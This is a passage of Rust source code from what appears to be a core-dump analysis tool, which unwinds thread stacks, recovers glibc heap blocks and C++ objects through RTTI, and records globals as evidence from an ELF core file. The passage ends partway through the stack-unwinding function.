//! Native (C / C++) runtime state, stack unwinding, glibc heap/RTTI recovery, and artifacts.

use crate::code_recon::{discover_eh_less_functions, CodeReport};
use crate::heap_glibc::{extract_printable_runs, recover_heap, HeapReport};
use crate::identify::RuntimeIdentity;
use crate::{
    make_code_records, make_identity_observation, syscalls_name, CapturedBlobRecord, CodeRepRecord,
    CodeUnitRecord, EvidenceRecordItem, RuntimeLinkRecord, RuntimeObjectRecord, RuntimeRootRecord,
    TargetAnalysisResult, TargetObservationRecord,
};
use rayon::prelude::*;
use regex::bytes::Regex as BytesRegex;
use rrudrok_core::elf_core::{ElfCore, MappingInfo, PodTarget, PrStatus};
use rrudrok_core::elf_image::{
    demangle_symbol, ElfAnalysisContext, UnwoundFrame, DWARF_RA, DWARF_RSP,
};
use std::collections::{BTreeMap, HashMap, HashSet};

#[derive(Debug, Clone)]
pub struct CppObjectCandidate {
    pub slot_va: u64,
    pub vtable_address_point: u64,
    pub vtable_symbol: Option<String>,
    pub typeinfo_va: Option<u64>,
    pub type_name_mangled: Option<String>,
    pub type_name: String,
    pub vtable_origin: String,
    pub offset_to_top: i64,
    pub module_path: Option<String>,
    pub allocation_address: Option<u64>,
    pub object_at_block_start: bool,
}

pub fn analyze_native(
    target: &PodTarget,
    core: &ElfCore,
    identity: &RuntimeIdentity,
) -> TargetAnalysisResult {
    analyze_native_with_progress(
        target,
        core,
        identity,
        &rrudrok_core::progress::Reporter::default(),
    )
}

pub fn analyze_native_with_progress(
    target: &PodTarget,
    core: &ElfCore,
    identity: &RuntimeIdentity,
    progress: &rrudrok_core::progress::Reporter,
) -> TargetAnalysisResult {
    let stage = progress.start("native", "ELF images / symbols / function boundaries");
    let mut ctx = ElfAnalysisContext::build(core);
    discover_eh_less_functions(core, &mut ctx);
    stage.finish("complete");
    let prefix = format!("runtime:core:{}", target.target_id);
    let core_input_id = format!("core:{}", target.target_id);
    let mut issues: Vec<String> = Vec::new();

    let stage = progress.start("native", "thread stacks / saved CPU state");
    // 1. Thread stack unwinding (CFI + FP + call-site stack_scan fallback).
    let threads_json: Vec<serde_json::Value> = core
        .prstatus
        .iter()
        .map(|pr| unwind_thread_full(core, &ctx, pr))
        .collect();

    let mut frame_seed_pcs = Vec::new();
    for pr in &core.prstatus {
        frame_seed_pcs.push(pr.rip);
    }
    for tj in &threads_json {
        if let Some(frames) = tj.get("frames").and_then(|v| v.as_array()) {
            for f in frames {
                if let Some(pc_hex) = f.get("pc").and_then(|v| v.as_str()) {
                    if let Ok(pc) = u64::from_str_radix(pc_hex.trim_start_matches("0x"), 16) {
                        frame_seed_pcs.push(pc);
                    }
                }
            }
        }
    }

    stage.finish("complete");
    let stage = progress.start("native", "heap / typed objects");
    // 3. glibc heap census + C++ RTTI / vptr discovery before code lifting.
    let heap = recover_heap(core);
    issues.extend(heap.issues.iter().map(|s| format!("heap: {s}")));
    let (cpp_objects, rtti_issues) = discover_cpp_objects(core, &ctx, &heap);
    issues.extend(rtti_issues);

    let mut native_ctx = crate::code_recon::NativeCodeContext::default();
    let mut cpp_slot_type: HashMap<u64, String> = HashMap::new();
    for co in &cpp_objects {
        cpp_slot_type
            .entry(co.slot_va)
            .or_insert_with(|| co.type_name.clone());
        native_ctx
            .vtables_by_addr
            .entry(co.vtable_address_point)
            .or_insert_with(|| {
                let mut methods_by_offset = HashMap::new();
                for k in 0..16u64 {
                    if let Some(mptr) = core.read_u64(co.vtable_address_point + k * 8) {
                        if let Some(mname) = ctx.resolve_call_target(mptr) {
                            methods_by_offset.insert(k * 8, mname);
                        }
                    }
                }
                crate::code_recon::VtableMethodMap {
                    owner_type: co.type_name.clone(),
                    methods_by_offset,
                }
            });
    }
    let rw_refs = crate::code_recon::discover_main_rw_global_refs(core, &ctx);
    for sym in &ctx.object_symbols {
        if let Some(pt) = core.read_u64(sym.addr) {
            if let Some(cls) = cpp_slot_type.get(&pt) {
                native_ctx.ptr_types_by_global.insert(sym.addr, cls.clone());
            }
        }
    }
    for &(va, _) in &rw_refs {
        if let Some(pt) = core.read_u64(va) {
            if let Some(cls) = cpp_slot_type.get(&pt) {
                native_ctx
                    .ptr_types_by_global
                    .entry(va)
                    .or_insert_with(|| cls.clone());
            }
        }
    }
    crate::code_idioms::populate_native_live_globals(core, &ctx, &rw_refs, &mut native_ctx);

    stage.finish("complete");
    let stage = progress.start("native", "functions / disassembly / pseudocode");
    // 2. Machine code reconstruction with C++/C vtable & live global annotations.
    let is_cpp = identity.language_hint.contains("cpp")
        || ctx
            .symbols_by_addr
            .values()
            .any(|s| s.raw_name.starts_with("_Z"));
    let dialect = if is_cpp {
        crate::code_recon::RuntimeDialect::NativeCpp
    } else {
        crate::code_recon::RuntimeDialect::NativeC
    };
    let code = crate::code_recon::reconstruct_code_with_full_context(
        core,
        &ctx,
        dialect,
        None,
        Some(&native_ctx),
        &frame_seed_pcs,
        None,
    );
    issues.extend(code.issues.clone());

    stage.finish("complete");
    let stage = progress.start("native", "values / evidence records");
    // 4. Native artifacts & evidence links (envp unmasked, heap text, URLs, APIs, vptrs).
    let (artifacts, relations) = extract_native_artifacts(core, &heap, &cpp_objects, &code);

    let result = build_native_result(
        target,
        core,
        identity,
        &prefix,
        &core_input_id,
        &ctx,
        threads_json,
        code,
        heap,
        cpp_objects,
        artifacts,
        relations,
        issues,
    );
    stage.finish(&result.status);
    result
}

#[allow(clippy::too_many_arguments)]
fn build_native_result(
    target: &PodTarget,
    _core: &ElfCore,
    identity: &RuntimeIdentity,
    prefix: &str,
    core_input_id: &str,
    ctx: &ElfAnalysisContext,
    mut threads_json: Vec<serde_json::Value>,
    code: CodeReport,
    heap: HeapReport,
    cpp_objects: Vec<CppObjectCandidate>,
    artifacts: Vec<serde_json::Value>,
    relations: Vec<serde_json::Value>,
    issues: Vec<String>,
) -> TargetAnalysisResult {
    let mut records: Vec<EvidenceRecordItem> = Vec::new();
    let mut observations: Vec<TargetObservationRecord> = Vec::new();
    let mut code_units: Vec<CodeUnitRecord> = Vec::new();
    let mut code_reps: Vec<CodeRepRecord> = Vec::new();
    let mut blobs: Vec<CapturedBlobRecord> = Vec::new();
    let mut runtime_objects: Vec<RuntimeObjectRecord> = Vec::new();

    // Dedup issues
    let mut seen_issues = HashSet::new();
    let unique_issues: Vec<String> = issues
        .into_iter()
        .filter(|i| seen_issues.insert(i.clone()))
        .collect();

    let state_status = if unique_issues.is_empty() {
        "complete"
    } else {
        "partial"
    };

    // Identity observation
    let ident_payload = serde_json::json!({
        "runtime": "native",
        "identification": identity,
        "language_hint": identity.language_hint,
        "language_evidence": identity.language_evidence,
        "backend": "elf_resident_cfi_x86_64",
        "status": state_status,
        "capture_status": target.capture_status,
        "main_image": target.executable,
        "modules": ctx.images.len(),
        "issues": unique_issues,
        "execution_history": false,
    });
    make_identity_observation(
        target,
        prefix,
        core_input_id,
        ident_payload,
        "available",
        &mut records,
        &mut observations,
    );

    // Code units + representations + machine_code blobs
    make_code_records(
        target,
        prefix,
        core_input_id,
        "native_function",
        "native_runtime_analyzer",
        "0.1.0",
        &code,
        &mut records,
        &mut code_units,
        &mut code_reps,
        &mut blobs,
    );

    // Annotate thread frames with reconstructed code_unit references
    let decoded_starts: HashSet<String> = code
        .functions
        .iter()
        .map(|f| format!("{:#x}", f.start))
        .collect();
    for (idx, tj) in threads_json.iter_mut().enumerate() {
        if let Some(frames) = tj.get_mut("frames").and_then(|v| v.as_array_mut()) {
            for f in frames.iter_mut() {
                let fa = f
                    .get("function_address")
                    .and_then(|v| v.as_str())
                    .map(|s| s.to_string());
                if let Some(addr_hex) = fa {
                    if decoded_starts.contains(&addr_hex) {
                        let raw_hex = addr_hex.trim_start_matches("0x");
                        if let Some(obj) = f.as_object_mut() {
                            obj.insert(
                                "code_unit".to_string(),
                                serde_json::json!(format!("{prefix}:function:{raw_hex}")),
                            );
                        }
                    }
                }
            }
        }
        let rec_id = format!("{prefix}:frames:{idx}");
        records.push(EvidenceRecordItem {
            record_id: rec_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "frames".to_string(),
            detail_file: Some("runtime-state.json".to_string()),
            json_pointer: Some(format!("/threads/{idx}")),
            payload: tj.clone(),
        });
        observations.push(TargetObservationRecord {
            target_id: target.target_id.clone(),
            section: "frames".to_string(),
            record_id: rec_id,
            status: "available".to_string(),
        });
    }

    // Heap summary memory observation
    let heap_rec_id = format!("{prefix}:heap");
    records.push(EvidenceRecordItem {
        record_id: heap_rec_id.clone(),
        target_id: target.target_id.clone(),
        input_id: core_input_id.to_string(),
        kind: "memory".to_string(),
        detail_file: Some("runtime-state.json".to_string()),
        json_pointer: Some("/heap".to_string()),
        payload: serde_json::json!({ "heap": heap.summary_json() }),
    });
    observations.push(TargetObservationRecord {
        target_id: target.target_id.clone(),
        section: "memory".to_string(),
        record_id: heap_rec_id,
        status: "available".to_string(),
    });

    // Heap block runtime objects (skipping blocks owned at start by a C++ object)
    let cpp_block_starts: HashSet<u64> = cpp_objects
        .iter()
        .filter(|o| o.object_at_block_start)
        .filter_map(|o| o.allocation_address)
        .collect();
    let max_heap_objects = 1500usize;
    let mut emitted_heap = 0usize;
    let mut described_cache: HashMap<u64, Option<serde_json::Value>> = HashMap::new();
    for alloc in &heap.allocations {
        if cpp_block_starts.contains(&alloc.address) {
            continue;
        }
        let slice_len = alloc.size.min(4096);
        let texts = _core
            .read_virt(alloc.address, slice_len)
            .map(|b| extract_printable_runs(&b, 4, 16))
            .unwrap_or_default();
        let desc = describe_heap_block(_core, &heap, ctx, alloc.address, alloc.size);
        let pointers = desc
            .as_ref()
            .and_then(|d| d.get("pointers").cloned())
            .unwrap_or_else(|| serde_json::json!([]));
        if desc.is_some() {
            described_cache.insert(alloc.address, desc);
        }
        if texts.is_empty()
            && pointers.as_array().map(|a| a.is_empty()).unwrap_or(true)
            && emitted_heap >= max_heap_objects
        {
            continue;
        }
        let preview = texts.first().map(|t| {
            let s: String = t.text.chars().take(40).collect();
            s
        });
        let label = match preview {
            Some(ref p) => format!("heap block {} bytes \"{p}\"", alloc.size),
            None => format!("heap block {} bytes", alloc.size),
        };
        let obj_id = format!("{prefix}:object:heap:{:x}", alloc.address);
        let payload = serde_json::json!({
            "address": format!("{:#x}", alloc.address),
            "size": alloc.size,
            "chunk": format!("{:#x}", alloc.chunk),
            "arena": alloc.arena,
            "state": alloc.state,
            "pointers": pointers,
            "text": texts,
            "basis": "block bounds from glibc allocator headers; contents read by offset",
            "fields": "names and types are not in memory",
        });
        records.push(EvidenceRecordItem {
            record_id: obj_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "runtime_object".to_string(),
            detail_file: Some("runtime-state.json".to_string()),
            json_pointer: Some(format!("/heap_blocks/{emitted_heap}")),
            payload,
        });
        runtime_objects.push(RuntimeObjectRecord {
            object_id: obj_id,
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            address: Some(alloc.address),
            type_name: label,
            object_kind: "heap_block".to_string(),
            status: "observed".to_string(),
        });
        emitted_heap += 1;
        if emitted_heap >= 4000 {
            break;
        }
    }

    // C++ object candidates + types observations
    let mut type_counts: BTreeMap<String, (&CppObjectCandidate, usize)> = BTreeMap::new();
    let mut cpp_obj_by_addr: HashMap<u64, String> = HashMap::new();
    for (idx, item) in cpp_objects.iter().enumerate() {
        let obj_id = format!("{prefix}:object:cpp:{:x}", item.slot_va);
        cpp_obj_by_addr
            .entry(item.slot_va)
            .or_insert_with(|| obj_id.clone());
        if let Some(aa) = item.allocation_address {
            cpp_obj_by_addr.entry(aa).or_insert_with(|| obj_id.clone());
        }
        let alloc_ref = item
            .allocation_address
            .and_then(|a| heap.find(a))
            .or_else(|| heap.find(item.slot_va));
        let allocation_json = alloc_ref.map(|b| {
            serde_json::json!({
                "address": format!("{:#x}", b.address),
                "size": b.size,
                "object_at_block_start": b.address == item.slot_va,
            })
        });
        let contents_json = alloc_ref
            .and_then(|b| {
                described_cache
                    .get(&b.address)
                    .cloned()
                    .unwrap_or_else(|| describe_heap_block(_core, &heap, ctx, b.address, b.size))
            })
            .or_else(|| describe_heap_block(_core, &heap, ctx, item.slot_va, 128));
        let storage = if alloc_ref.is_some() {
            "heap"
        } else {
            "static_or_stack"
        };
        let payload = serde_json::json!({
            "slot_va": format!("{:#x}", item.slot_va),
            "vtable_address_point": format!("{:#x}", item.vtable_address_point),
            "vtable_symbol": item.vtable_symbol,
            "typeinfo_va": item.typeinfo_va.map(|v| format!("{v:#x}")),
            "type_name_mangled": item.type_name_mangled,
            "type_name": item.type_name,
            "vtable_origin": item.vtable_origin,
            "offset_to_top": item.offset_to_top,
            "module": item.module_path,
            "storage": storage,
            "allocation_address": item.allocation_address.map(|a| format!("{a:#x}")),
            "object_at_block_start": item.object_at_block_start,
            "allocation": allocation_json,
            "contents": contents_json,
        });
        records.push(EvidenceRecordItem {
            record_id: obj_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "runtime_object".to_string(),
            detail_file: Some("runtime-state.json".to_string()),
            json_pointer: Some(format!("/cpp_objects/{idx}")),
            payload,
        });
        runtime_objects.push(RuntimeObjectRecord {
            object_id: obj_id,
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            address: Some(item.slot_va),
            type_name: item.type_name.clone(),
            object_kind: "cpp_vtable_instance".to_string(),
            status: "candidate".to_string(),
        });
        let entry = type_counts
            .entry(item.type_name.clone())
            .or_insert((item, 0));
        entry.1 += 1;
    }

    for (idx, (type_name, (sample, count))) in type_counts.into_iter().enumerate() {
        let rec_id = format!("{prefix}:type:{idx}");
        records.push(EvidenceRecordItem {
            record_id: rec_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "types".to_string(),
            detail_file: None,
            json_pointer: None,
            payload: serde_json::json!({
                "type_name": type_name,
                "language": "c++",
                "mangled": sample.type_name_mangled,
                "vtable_address_point": format!("{:#x}", sample.vtable_address_point),
                "typeinfo": sample.typeinfo_va.map(|v| format!("{v:#x}")),
                "origin": sample.vtable_origin,
                "module": sample.module_path,
                "instances": count,
                "fields": "not recoverable from a Core without debug information",
            }),
        });
        observations.push(TargetObservationRecord {
            target_id: target.target_id.clone(),
            section: "types".to_string(),
            record_id: rec_id,
            status: "available".to_string(),
        });
    }

    // Collect named data/TLS globals + glibc FILE* handles -> runtime_objects / runtime_roots / runtime_links
    let mut runtime_roots: Vec<RuntimeRootRecord> = Vec::new();
    let mut runtime_links: Vec<RuntimeLinkRecord> = Vec::new();
    let main_clean = _core
        .main_image_path()
        .map(|p| p.strip_suffix(" (deleted)").unwrap_or(p))
        .unwrap_or("");
    let mut sorted_obj_syms: Vec<_> = ctx
        .object_symbols
        .iter()
        .filter(|s| {
            !s.is_tls
                && s.addr != 0
                && !s.name.starts_with("__")
                && !s.name.starts_with("_ZTV")
                && !s.name.starts_with("_ZTI")
        })
        .collect();
    sorted_obj_syms.sort_by_key(|s| {
        let clean = s
            .image_path
            .strip_suffix(" (deleted)")
            .unwrap_or(&s.image_path);
        let is_main = !main_clean.is_empty() && clean == main_clean;
        (!is_main, s.addr)
    });
    for (g_idx, sym) in sorted_obj_syms.into_iter().take(400).enumerate() {
        let read_sz = (sym.size as usize).clamp(8, 256);
        let Some(gbytes) = _core.read_virt(sym.addr, read_sz) else {
            continue;
        };
        let ptr_target = (gbytes.len() >= 8)
            .then(|| u64::from_le_bytes(gbytes[0..8].try_into().unwrap()))
            .filter(|&w| w >= 0x1_0000 && _core.find_mapping(w).is_some_and(|m| m.is_readable()));
        if let Some(pt) = ptr_target {
            if let Some(cpp_obj_id) = cpp_obj_by_addr.get(&pt) {
                runtime_roots.push(RuntimeRootRecord {
                    root_id: format!("{prefix}:root:global_cpp:{g_idx}"),
                    target_id: target.target_id.clone(),
                    input_id: core_input_id.to_string(),
                    kind: "global_var".to_string(),
                    root_name: Some(sym.name.clone()),
                    goroutine_address: None,
                    frame_index: None,
                    slot_address: sym.addr,
                    value_address: Some(pt),
                    func_name: None,
                    raw_pc: None,
                    argp: None,
                    frame_identity: None,
                    status: "confirmed".to_string(),
                    target_object_id: Some(cpp_obj_id.clone()),
                    basis: "main_rw_global_pointer".to_string(),
                });
            }
        }
        let stdio_fd = ptr_target.and_then(|pt| {
            let fbytes = _core.read_virt(pt, 128)?;
            let flags = u32::from_le_bytes(fbytes[0..4].try_into().ok()?);
            let fileno = i32::from_le_bytes(fbytes[112..116].try_into().ok()?);
            ((flags & 0xffff_0000) == 0xfbad_0000 && (0..1024).contains(&fileno))
                .then_some((pt, fileno))
        });
        let dwarf_ty = ctx
            .dwarf_index
            .as_ref()
            .and_then(|di| di.globals.iter().find(|dg| dg.name == sym.name))
            .and_then(|dg| (!dg.type_name.is_empty()).then(|| dg.type_name.clone()));
        let obj_id = format!("{prefix}:object:global:{g_idx}:{:x}", sym.addr);
        let root_id = format!("{prefix}:root:global:{g_idx}");
        let (kind_label, payload_val) = if let Some((fp_va, fd)) = stdio_fd {
            (
                "native_stdio_file",
                serde_json::json!({
                    "name": sym.name,
                    "slot_va": format!("{:#x}", sym.addr),
                    "file_ptr": format!("{fp_va:#x}"),
                    "Sysfd": fd,
                    "type_name": dwarf_ty.clone().unwrap_or_else(|| "FILE*".to_string()),
                    "holder": format!("global:{}", sym.name),
                    "basis": "elf_symtab_object+_IO_FILE",
                }),
            )
        } else {
            let str_preview = ptr_target
                .and_then(|pt| read_ascii_at(_core, pt, 256))
                .or_else(|| read_ascii_at(_core, sym.addr, read_sz));
            (
                "native_global",
                serde_json::json!({
                    "name": sym.name,
                    "slot_va": format!("{:#x}", sym.addr),
                    "size": sym.size,
                    "target_va": ptr_target.map(|p| format!("{p:#x}")),
                    "type_name": dwarf_ty.clone().unwrap_or_else(|| format!("global[{}]", sym.size)),
                    "holder": format!("global:{}", sym.name),
                    "value": str_preview.map(serde_json::Value::String).unwrap_or_else(|| serde_json::json!(format!("0x{}", hex::encode(&gbytes[..gbytes.len().min(64)])))),
                    "basis": "elf_symtab_object",
                }),
            )
        };
        records.push(EvidenceRecordItem {
            record_id: obj_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "runtime_object".to_string(),
            detail_file: Some("runtime-state.json".to_string()),
            json_pointer: Some(format!("/globals/{g_idx}")),
            payload: payload_val,
        });
        runtime_objects.push(RuntimeObjectRecord {
            object_id: obj_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            address: Some(sym.addr),
            type_name: dwarf_ty.unwrap_or_else(|| sym.name.clone()),
            object_kind: kind_label.to_string(),
            status: "observed".to_string(),
        });
        runtime_roots.push(RuntimeRootRecord {
            root_id: root_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "global_var".to_string(),
            root_name: Some(sym.name.clone()),
            goroutine_address: None,
            frame_index: None,
            slot_address: sym.addr,
            value_address: ptr_target,
            func_name: None,
            raw_pc: None,
            argp: None,
            frame_identity: None,
            status: "confirmed".to_string(),
            target_object_id: Some(obj_id.clone()),
            basis: "elf_symtab_stt_object".to_string(),
        });
        if let Some(pt) = ptr_target {
            runtime_links.push(RuntimeLinkRecord {
                link_id: format!("{prefix}:link:global:{g_idx}"),
                target_id: target.target_id.clone(),
                input_id: core_input_id.to_string(),
                source_id: root_id,
                dst_id: obj_id,
                relationship: "points_to".to_string(),
                member_name: Some(sym.name.clone()),
                element_index: None,
                status: "observed".to_string(),
                record_id: Some(format!("{pt:#x}")),
                basis: "elf_symtab_pointer".to_string(),
            });
        }
    }

    // Unnamed RIP-relative RW globals inside the main binary (.data/.bss)
    for (rw_idx, (va, span_len)) in crate::code_recon::discover_main_rw_global_refs(_core, ctx)
        .into_iter()
        .enumerate()
    {
        let Some(gbytes) = _core.read_virt(va, span_len) else {
            continue;
        };
        let ptr_target = (gbytes.len() >= 8)
            .then(|| u64::from_le_bytes(gbytes[0..8].try_into().unwrap()))
            .filter(|&w| w >= 0x1_0000 && _core.find_mapping(w).is_some_and(|m| m.is_readable()));
        let name = format!("rw_global@{va:#x}");
        if let Some(pt) = ptr_target {
            if let Some(cpp_obj_id) = cpp_obj_by_addr.get(&pt) {
                runtime_roots.push(RuntimeRootRecord {
                    root_id: format!("{prefix}:root:rw_cpp:{rw_idx}"),
                    target_id: target.target_id.clone(),
                    input_id: core_input_id.to_string(),
                    kind: "global_var".to_string(),
                    root_name: Some(name.clone()),
                    goroutine_address: None,
                    frame_index: None,
                    slot_address: va,
                    value_address: Some(pt),
                    func_name: None,
                    raw_pc: None,
                    argp: None,
                    frame_identity: None,
                    status: "confirmed".to_string(),
                    target_object_id: Some(cpp_obj_id.clone()),
                    basis: "main_rw_global_pointer".to_string(),
                });
            }
        }
        let str_preview = ptr_target
            .and_then(|pt| read_ascii_at(_core, pt, 256))
            .or_else(|| read_ascii_at(_core, va, span_len));
        let raw_hex = format!("0x{}", hex::encode(&gbytes[..gbytes.len().min(64)]));
        let val_json = str_preview
            .map(serde_json::Value::String)
            .unwrap_or_else(|| serde_json::json!(raw_hex));
        let obj_id = format!("{prefix}:object:rw_global:{rw_idx}:{va:x}");
        let root_id = format!("{prefix}:root:rw_global:{rw_idx}");
        let payload = serde_json::json!({
            "name": name,
            "slot_va": format!("{va:#x}"),
            "size": span_len,
            "target_va": ptr_target.map(|p| format!("{p:#x}")),
            "type_name": "main_rw_global",
            "holder": format!("global:{name}"),
            "value": val_json,
            "raw_hex": raw_hex,
            "basis": "main_rip_rel_rw_global",
        });
        records.push(EvidenceRecordItem {
            record_id: obj_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "runtime_object".to_string(),
            detail_file: Some("runtime-state.json".to_string()),
            json_pointer: Some(format!("/rw_globals/{rw_idx}")),
            payload,
        });
        runtime_objects.push(RuntimeObjectRecord {
            object_id: obj_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            address: Some(va),
            type_name: "main_rw_global".to_string(),
            object_kind: "native_global".to_string(),
            status: "observed".to_string(),
        });
        runtime_roots.push(RuntimeRootRecord {
            root_id: root_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "global_var".to_string(),
            root_name: Some(name.clone()),
            goroutine_address: None,
            frame_index: None,
            slot_address: va,
            value_address: ptr_target,
            func_name: None,
            raw_pc: None,
            argp: None,
            frame_identity: None,
            status: "confirmed".to_string(),
            target_object_id: Some(obj_id.clone()),
            basis: "main_rip_rel_rw_global".to_string(),
        });
        if let Some(pt) = ptr_target {
            runtime_links.push(RuntimeLinkRecord {
                link_id: format!("{prefix}:link:rw_global:{rw_idx}"),
                target_id: target.target_id.clone(),
                input_id: core_input_id.to_string(),
                source_id: root_id,
                dst_id: obj_id,
                relationship: "points_to".to_string(),
                member_name: Some(name),
                element_index: None,
                status: "observed".to_string(),
                record_id: Some(format!("{pt:#x}")),
                basis: "main_rip_rel_rw_global_pointer".to_string(),
            });
        }
    }

    // Native stack initial argv vector + known library structures + artifacts & relations
    for (idx, item) in
        crate::lib_extract::extract_native_and_rust_libraries(_core, ctx, &heap, false)
            .into_iter()
            .enumerate()
    {
        let rec_id = format!("{prefix}:lib:{idx}:{}", item.kind);
        records.push(EvidenceRecordItem {
            record_id: rec_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: item.kind.clone(),
            detail_file: None,
            json_pointer: None,
            payload: item.payload,
        });
        runtime_objects.push(RuntimeObjectRecord {
            object_id: rec_id,
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            address: Some(item.address),
            type_name: item.type_name,
            object_kind: item.kind,
            status: "observed".to_string(),
        });
    }
    if let Some(pvec) = extract_initial_stack_argv(_core) {
        records.push(EvidenceRecordItem {
            record_id: format!("{prefix}:process_vector"),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "native_process_vector".to_string(),
            detail_file: Some("artifacts.json".to_string()),
            json_pointer: Some("/process_vector".to_string()),
            payload: pvec,
        });
    }
    for (idx, art) in artifacts.iter().enumerate() {
        let rec_id = format!("{prefix}:artifacts:{idx}");
        records.push(EvidenceRecordItem {
            record_id: rec_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "memory".to_string(),
            detail_file: Some("artifacts.json".to_string()),
            json_pointer: Some(format!("/artifacts/{idx}")),
            payload: serde_json::json!({ "artifact": art }),
        });
        observations.push(TargetObservationRecord {
            target_id: target.target_id.clone(),
            section: "memory".to_string(),
            record_id: rec_id,
            status: "available".to_string(),
        });
    }
    for (idx, rel) in relations.iter().enumerate() {
        let rec_id = format!("{prefix}:relations:{idx}");
        records.push(EvidenceRecordItem {
            record_id: rec_id.clone(),
            target_id: target.target_id.clone(),
            input_id: core_input_id.to_string(),
            kind: "memory".to_string(),
            detail_file: Some("artifacts.json".to_string()),
            json_pointer: Some(format!("/relations/{idx}")),
            payload: serde_json::json!({ "relation": rel }),
        });
        observations.push(TargetObservationRecord {
            target_id: target.target_id.clone(),
            section: "memory".to_string(),
            record_id: rec_id,
            status: "available".to_string(),
        });
    }

    let decoded_count = code
        .functions
        .iter()
        .filter(|f| !f.instructions.is_empty())
        .count();
    let frame_count: usize = threads_json
        .iter()
        .filter_map(|t| t.get("frames").and_then(|v| v.as_array()).map(|a| a.len()))
        .sum();
    let obj_count = runtime_objects.len();
    let obj_status = if heap.foreign_heap && obj_count == 0 {
        "unsupported"
    } else {
        "complete"
    };
    let capabilities = crate::build_native_capabilities(
        &target.target_id,
        &code.status,
        decoded_count,
        &code.issues,
        obj_status,
        obj_count,
        &heap.issues,
        state_status,
        frame_count,
        &unique_issues,
        cpp_objects.len(),
    );

    let overall_status = if unique_issues.is_empty() {
        "complete"
    } else {
        "partial"
    }
    .to_string();

    TargetAnalysisResult {
        target_id: target.target_id.clone(),
        engine: "runtime".to_string(),
        runtime: "native".to_string(),
        version: None,
        status: overall_status,
        records,
        observations,
        code_units,
        code_reps,
        blobs,
        runtime_objects,
        goroutines: Vec::new(),
        capabilities,
        runtime_issues: crate::build_warnings(
            &target.target_id,
            "native_analysis_incomplete",
            &unique_issues,
        ),
        core_scan: None,
        runtime_roots,
        runtime_links,
    }
}

/// Unwind OS thread using DWARF CFI + FP fallback + executable-call stack scan fallback.
pub fn unwind_thread_full(
    core: &ElfCore,
    ctx: &ElfAnalysisContext,
    pr: &PrStatus,
) -> serde_json::Value {
    let syscall_nr = pr.orig_rax as i64;
    let syscall = if pr.orig_rax != u64::MAX && syscall_nr >= 0 {
        Some(syscalls_name(syscall_nr))
    } else {
        None
    };

    let mut base_frames = ctx.unwind_thread(core, pr, 256);
    let mut stop_reason = if base_frames.is_empty() {
        "no initial PC".to_string()
    } else {
        "outermost frame".to_string()
    };

    // If unwinding stopped cleanly at _start / main / libc_start_main, it's complete.
    // Otherwise check whether a stack_scan below the last SP recovers caller frames (like stripped libc/mutex stubs).
    let last_fn = base_frames
        .last()
        .and_then(|f| f.function.as_deref())
        .unwrap_or("");
    let reached_outer = matches!(
        last_fn,
        "_start"
            | "__libc_start_main"
            | "__libc_start_call_main"
            | "start_thread"
            | "clone"
            | "clone3"
    );
    if !reached_outer && !base_frames.is_empty() && base_frames.len() < 128 {
        let mut cursor_sp = base_frames.last().map(|f| f.sp).unwrap_or(pr.rsp);
        let mut seen_pcs: HashSet<u64> = base_frames.iter().map(|f| f.pc).collect();
        for _scan in 0..8 {
            let Some((slot, ret_pc)) = scan_stack_return(core, ctx, cursor_sp) else {
                break;
            };
            if !seen_pcs.insert(ret_pc) {
                break;
            }
            let lookup = ret_pc.saturating_sub(1);
            let (fn_name, fn_addr, img_path) = ctx
                .resolve_address(lookup)
                .map(|(n, s, p)| (Some(n), s, Some(p.to_string())))
                .unwrap_or((None, None, ctx.image_for(lookup).map(|i| i.path.clone())));
            base_frames.push(UnwoundFrame {
                index: base_frames.len(),
                pc: ret_pc,
                sp: slot + 8,
                function: fn_name,
                function_address: fn_addr,
                image: img_path,
                method: "stack_scan".to_string(),
            });
            // Continue CFI from that scanned return frame!
            let mut next_pr = pr.clone();
            next_pr.rip = ret_pc;
            next_pr.rsp = slot + 8;
            let tail = ctx.unwind_thread(core, &next_pr, 64);
            for mut tf in tail.into_iter().skip(1) {
                if !seen_pcs.insert(tf.pc) {
                    break;
                }
                tf.index = base_frames.len();
                base_frames.push(tf);
            }
            let new_last = base_frames
                .last()
                .and_then(|f| f.function.as_deref())
                .unwrap_or("");
            if matches!(
                new_last,
                "_start" | "__libc_start_main" | "__libc_start_call_main" | "start_thread"
            ) {
                break;
            }
            cursor_sp = base_frames.last().map(|f| f.sp).unwrap_or(slot + 8);
        }
    }

    if base_frames.len() <= 1 && !reached_outer {
        stop_reason = "stack end (no unwind info, no return address above)".to_string();
    }

    let frame_dicts: Vec<serde_json::Value> = base_frames
        .iter()
        .enumerate()
        .map(|(i, f)| {
            let clean_fn = f.function.as_deref().map(clean_fn_name);
            let offset = f.function_address.and_then(|a| f.pc.checked_sub(a));
            serde_json::json!({
                "index": i,
                "pc": format!("{:#x}", f.pc),
                "sp": format!("{:#x}", f.sp),
                "function": clean_fn,
                "symbol": f.function,
                "function_address": f.function_address.map(|a| format!("{a:#x}")),
                "offset": offset,
                "image": f.image,
                "method": f.method,
                "frame_status": if i == 0 { "observed" } else { "unwound" },
            })
        })
        .collect();

    let _ = (DWARF_RA, DWARF_RSP);
    let syscall_args = if syscall.is_some() {
        vec![pr.rdi, pr.rsi, pr.rdx, pr.r10, pr.r8, pr.r9]
    } else {
        Vec::new()
    };

    serde_json::json!({
        "tid": pr.pid,
        "name": core::option::Option::<String>::None,
        "syscall": syscall,
